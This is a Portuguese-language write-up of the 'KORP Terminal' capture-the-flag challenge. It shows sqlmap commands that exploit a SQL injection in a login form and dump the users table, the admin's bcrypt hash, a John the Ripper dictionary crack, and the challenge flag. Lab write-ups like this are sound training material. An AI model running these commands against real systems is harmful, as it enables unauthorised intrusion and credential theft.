# Challenge - KORP Terminal

**Dificuldade:** Very Easy  
**Vulnerabilidade:** SQL Injection

## 1. Reconhecimento

A página inicial do desafio apresenta um formulário de login. Na resposta da requisição inicial, foi identificado o seguinte header:

```http
Server: Werkzeug/3.0.1 Python/3.12.2
```

Isso indica que a aplicação provavelmente utiliza Flask, framework Python que utiliza o Werkzeug.

Um fuzzing de diretórios mostrou que o único endpoint disponível era `/`, que aceitava os métodos GET e POST.

## 2. Exploração

Ao enviar uma aspas simples (`'`) em um dos campos do login, a aplicação retornou um erro HTTP 500, expondo informações da consulta SQL:

```text
1064 (42000): You have an error in your SQL syntax;
Check the manual that corresponds to your MariaDB server version
```

O erro indica que a entrada fornecida está interferindo na estrutura da query, evidenciando uma possível SQL Injection.

Para automatizar a exploração, utilizei o SQLMap:

```bash
sqlmap -r request.txt --batch
```

Após identificar a vulnerabilidade, realizei a enumeração da tabela `users` do banco `korp_terminal`:

```bash
sqlmap -r request.txt --batch --ignore-code 401 -dbms=mysql -D korp_terminal -T users --columns
```

Em seguida, extraí os dados da coluna `username`:

```bash
sqlmap -r request.txt --batch --ignore-code 401 -dbms=mysql -D korp_terminal -T users -C username --dump
```

O dump revelou o usuário administrador e sua respectiva hash:

```text
admin | $2b$12$OF1QqLVkMFUwJrl1J1YG9u6FdAQZa6ByxFt/CkS/2HW8GA563yiv.
```

## 3. Quebra da hash

A hash utiliza bcrypt (`$2b$`), então utilizei o John the Ripper com a wordlist RockYou para realizar um ataque de dicionário:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

A senha encontrada foi:

```text
password123
```

Com a credencial do administrador, consegui acessar a aplicação e obter a flag.

## 4. Flag

```text
HTB{t3rm1n4l_cr4ck1ng_4nd_0th3r_sh3n4nig4n5}
```
